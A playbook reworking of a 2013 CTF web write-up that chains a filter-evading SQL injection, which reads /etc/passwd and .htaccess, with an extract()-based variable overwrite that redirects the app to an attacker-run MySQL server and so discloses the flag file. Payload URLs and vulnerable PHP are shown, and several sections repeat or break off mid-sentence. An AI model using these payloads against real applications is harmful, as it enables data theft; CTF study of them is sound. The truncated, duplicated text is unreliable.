# Secuinside CTF 2013 writeup – The Bank Robber

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5C6D427119F231C3`
> Repository: url/websec-wordpress-com-2f1e6900e8
> Original path: https://websec.wordpress.com/2013/05/26/secuinside-ctf-2013-writeup-the-bank-robber/
> Source: https://websec.wordpress.com/2013/05/26/secuinside-ctf-2013-writeup-the-bank-robber/
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Secuinside CTF 2013 Writeup The Bank Robber.html
**Difficulty:** 

## Description

This weekend I had a look at the secuinside CTF web challenges. As last year I really enjoyed them, thank you to the author. *The Bank Robber* was a website of a bank robber crew. It had two security vulnerabilities one had to identify and exploit step by step. First, a SQL Injection was exploited to read the applications source code. Then the source code was analyzed for a File Disclosure vulnerability to read the flag file.

## Concept

First, the application initializes some important paths in *$_BHVAR*: Then, it simulates magic_quotes_gpc=on and register_globals=on: At this point we can overwrite any previously declared variable, namely the $_BHVAR array and its elements because extract will register any GET parameter as variable in the global scope. For example, the key $_BHVAR[‘path_layout’] can be overwritten by using the following URL: http://{target_ip}:61080/Main_Site/TBR.php?_BHVAR%5Bpath_layout%5D=foobar Now lets see what we can do with this. The script includes two more files: We cannot trigger a RFI because allow_url_include=off and we cannot set the $_BHVAR[‘path_lib’] path to our FLAG file because a filename

## Objective

Reproduce the documented solution for Secuinside CTF 2013 writeup – The Bank Robber and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. SQL Injection
- 1.1 Filter Evasion
- 1.2 Find/Read Source Code
- 2. File Disclosure

## Tools

python, file

## Phases

### exploitation: 1. SQL Injection

A SQL Injection was located in the list of hacked bank websites that had a search feature. Next to a keyword, the search feature allowed to specify a type (NUM, ATTACKER, or URL) and there was obviously some URL rewriting going on. Searching for the keyword “*asd*” and the different types resulted in the following URLs: http://{target_ip}:61080/M.list.idx.asd http://{target_ip}:61080/M.list.url.asd http://{target_ip}:61080/M.list.attacker.asd It turned out, that the type was the $column name

```python
select * from hacked_list where $column like '%$word%' order by time desc
```

### analysis: 1.1 Filter Evasion

After I while I tried to read files with load_file(). To my surprise it seemed to work, but the length of the */etc/passwd* file I was trying to read was 11 characters. http://{target_ip}:61080/M.list.idx=(1)and(length(load_file(0x2F6574632F706173737764)and(length(load_file(0x2F6574632F706173737764)))=11)%2523.1 Reading the content char by char revealed that I just accessed the string */etc/passwd* I passed as argument to load_file(). It turned out, that the string *load_file* was replaced with

**Expected:** idx	path						layout_name	position
1	./book_store_skin/head.html	1			head
2	./book_store_skin/foot.html	1			foot
3	./reverted/h.htm			2			head
4	./reverted/f.htm			2			foot
...
function filtering($str){
 	$str = preg_replace("/select/","", $str);
 	$str = preg_replace("/union/","", $str);
 	$str = preg_replace("/from/","", $str);
 	$str = preg_replace("/load_file/","", $str);
 	$str = preg_replace("/ /","", $str);
 	return $str;
 }

### exploitation: 1.2 Find/Read Source Code

First, I tried to load the */etc/passwd* file, this time with *loadload_file_file* because the string *load_file* is deleted by the filter once, leaving another *load_file*: http://{target_ip}:61080/M.list.idx=%280%29uniload_fileon%252f%252fseleload_filect%252f%252f1,2,loadload_file_file%280x2F6574632F706173737764%29,4%2523.1 It worked. The */etc/passwd* contained the following line: Because there was some URL rewriting, I assumed a *.htaccess* file in the DocumentRoot. However, I could not acc

**Expected:** www-data:x:33:33:www-data:/var/www:/bin/sh
...
DocumentRoot /site
...
ReWriteEngine On

ReWriteRule ^$ ./Main_Site/TBR.php
RewriteRule ^layouts\/(.+) ./Main_Site/layouts/$1
ReWriteRule ^[M]\.([a-zA-Z]+)\.(.+)\.(.+)$ ./Main_Site/TBR.php?_type=M&_act=$1&column=$2&word=$3
ReWriteRule ^[P]\.home\.([12]) ./Main_Site/TBR.php?_type=P&_act=home&_skin=$1

ReWriteRule ^[P]\.([a-zA-Z]+)$ ./Main_Site/TBR.php?_type=P&_act=$1
ReWriteRule ^[M]\.([a-zA-Z]+) ./Main_Site/TBR.php?_type=M&_act=$1

### analysis: 2. File Disclosure

On top of the file */site/Main_Site/TBR.php* a hint is given where the flag file is located: It tells us that we cannot read the flag file */var/lib/php5/FLAG* with the SQL Injection because MySQL runs with a different user and the file is only readable to the user *root* and *www-data*. So we need to exploit the PHP script running with *www-data*. Lets analyze the script *TBR.php*.

**Expected:** /*
:: HINT ::
root@ubuntu:/var/lib/php5# pwd
/var/lib/php5
root@ubuntu:/var/lib/php5# ls -l FLAG
-r--r----- 1 root www-data 32 May 25 17:26 FLAG
root@ubuntu:/var/lib/php5#
*/

### analysis: 2.1 Code Analysis

First, the application initializes some important paths in *$_BHVAR*: Then, it simulates magic_quotes_gpc=on and register_globals=on: At this point we can overwrite any previously declared variable, namely the $_BHVAR array and its elements because extract will register any GET parameter as variable in the global scope. For example, the key $_BHVAR[‘path_layout’] can be overwritten by using the following URL: http://{target_ip}:61080/Main_Site/TBR.php?_BHVAR%5Bpath_layout%5D=foobar Now lets see

```bash
$_BHVAR = Array(
	'path_layout'	=>	'./layouts/',
	'path_lib'	=>	'./lib/',
	'path_module'	=>	'./modules/',
	'path_page'	=>	'./pages/',
	'path_tmp'	=>	'./tmp/'
);
```

**Expected:** if(!get_magic_quotes_gpc()){ /* escape all GPC superglobals */ }
if(!ini_get("register_globals")) extract($_GET);
...
include_once $_BHVAR['path_lib']."database.php";
include_once $_BHVAR['path_module']."_system/functions.php";
...
	'localhost',
 	'user'	=>	'bhack_db',
 	'pass'	=>	'bhack_p4zz',
 	'name'	=>	'BHACK_DB'
 );
?>

### analysis: 2.1 Code Analysis (command 2)

First, the application initializes some important paths in *$_BHVAR*: Then, it simulates magic_quotes_gpc=on and register_globals=on: At this point we can overwrite any previously declared variable, namely the $_BHVAR array and its elements because extract will register any GET parameter as variable in the global scope. For example, the key $_BHVAR[‘path_layout’] can be overwritten by using the following URL: http://{target_ip}:61080/Main_Site/TBR.php?_BHVAR%5Bpath_layout%5D=foobar Now lets see

```python
function db_conn(){
 	global $_BHVAR;
	mysql_connect($_BHVAR['db']['host'], $_BHVAR['db']['user'], $_BHVAR['db']['pass']);
	mysql_select_db($_BHVAR['db']['name']);
 }

 function get_layout($layout, $pos){
	$result = mysql_query("select path from _BH_layout where layout_name='$layout' and position='$pos'");
	$row = mysql_fetch_array($result);
	if (!isset($row['path'])){
		if ($pos = 'head'){
			return "./reverted/h.htm";
		} else {
			return "./reverted/f.htm";
		}
	}
	return $row['path'];
 }
```

**Expected:** if(!get_magic_quotes_gpc()){ /* escape all GPC superglobals */ }
if(!ini_get("register_globals")) extract($_GET);
...
include_once $_BHVAR['path_lib']."database.php";
include_once $_BHVAR['path_module']."_system/functions.php";
...
	'localhost',
 	'user'	=>	'bhack_db',
 	'pass'	=>	'bhack_p4zz',
 	'name'	=>	'BHACK_DB'
 );
?>

### analysis: 2.1 Code Analysis (command 3)

First, the application initializes some important paths in *$_BHVAR*: Then, it simulates magic_quotes_gpc=on and register_globals=on: At this point we can overwrite any previously declared variable, namely the $_BHVAR array and its elements because extract will register any GET parameter as variable in the global scope. For example, the key $_BHVAR[‘path_layout’] can be overwritten by using the following URL: http://{target_ip}:61080/Main_Site/TBR.php?_BHVAR%5Bpath_layout%5D=foobar Now lets see

```bash
$_skin = $_SESSION['skin'];

db_conn();
$head = $_BHVAR['path_layout'].get_layout($_skin, 'head');

echo file_get_contents($head);
```

**Expected:** if(!get_magic_quotes_gpc()){ /* escape all GPC superglobals */ }
if(!ini_get("register_globals")) extract($_GET);
...
include_once $_BHVAR['path_lib']."database.php";
include_once $_BHVAR['path_module']."_system/functions.php";
...
	'localhost',
 	'user'	=>	'bhack_db',
 	'pass'	=>	'bhack_p4zz',
 	'name'	=>	'BHACK_DB'
 );
?>

### analysis: 2.2 Redirecting the MySQL server

The trick is to let the application connect to our own MySQL server that returns a different HTML header filename, namely the path to our flag file. Lets have a look at the source code again: First, we overwrite $_BHVAR[‘path_lib’] so that the include of the database credentials fails. Then, we can register our own database credentials through register_globals. We leave the $_BHVAR[‘path_module’] as it is, so the include of the functions will not fail. Then, the function *db_conn()* will connect

```bash
$_skin = $_SESSION['skin'];

db_conn();
$head = $_BHVAR['path_layout'].get_layout($_skin, 'head');

echo file_get_contents($head);
```

**Expected:** include_once $_BHVAR['path_lib']."database.php";
include_once $_BHVAR['path_module']."_system/functions.php";
...
create database BHACK_DB;
grant all privileges on BHACK_DB.* to bhack_db identified by 'bhack_p4zz';
use BHACK_DB;
create table _BH_layout (idx INT, layout_name VARCHAR(255), position VARCHAR(10), path VARCHAR(255));
insert into _BH_layout VALUES (1, '1', 'head', '/var/lib/php5/FLAG');

## Source

- Repository: `url/websec-wordpress-com-2f1e6900e8`
- Path: `https://websec.wordpress.com/2013/05/26/secuinside-ctf-2013-writeup-the-bank-robber/`
- Commit: ``
- URL: https://websec.wordpress.com/2013/05/26/secuinside-ctf-2013-writeup-the-bank-robber/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
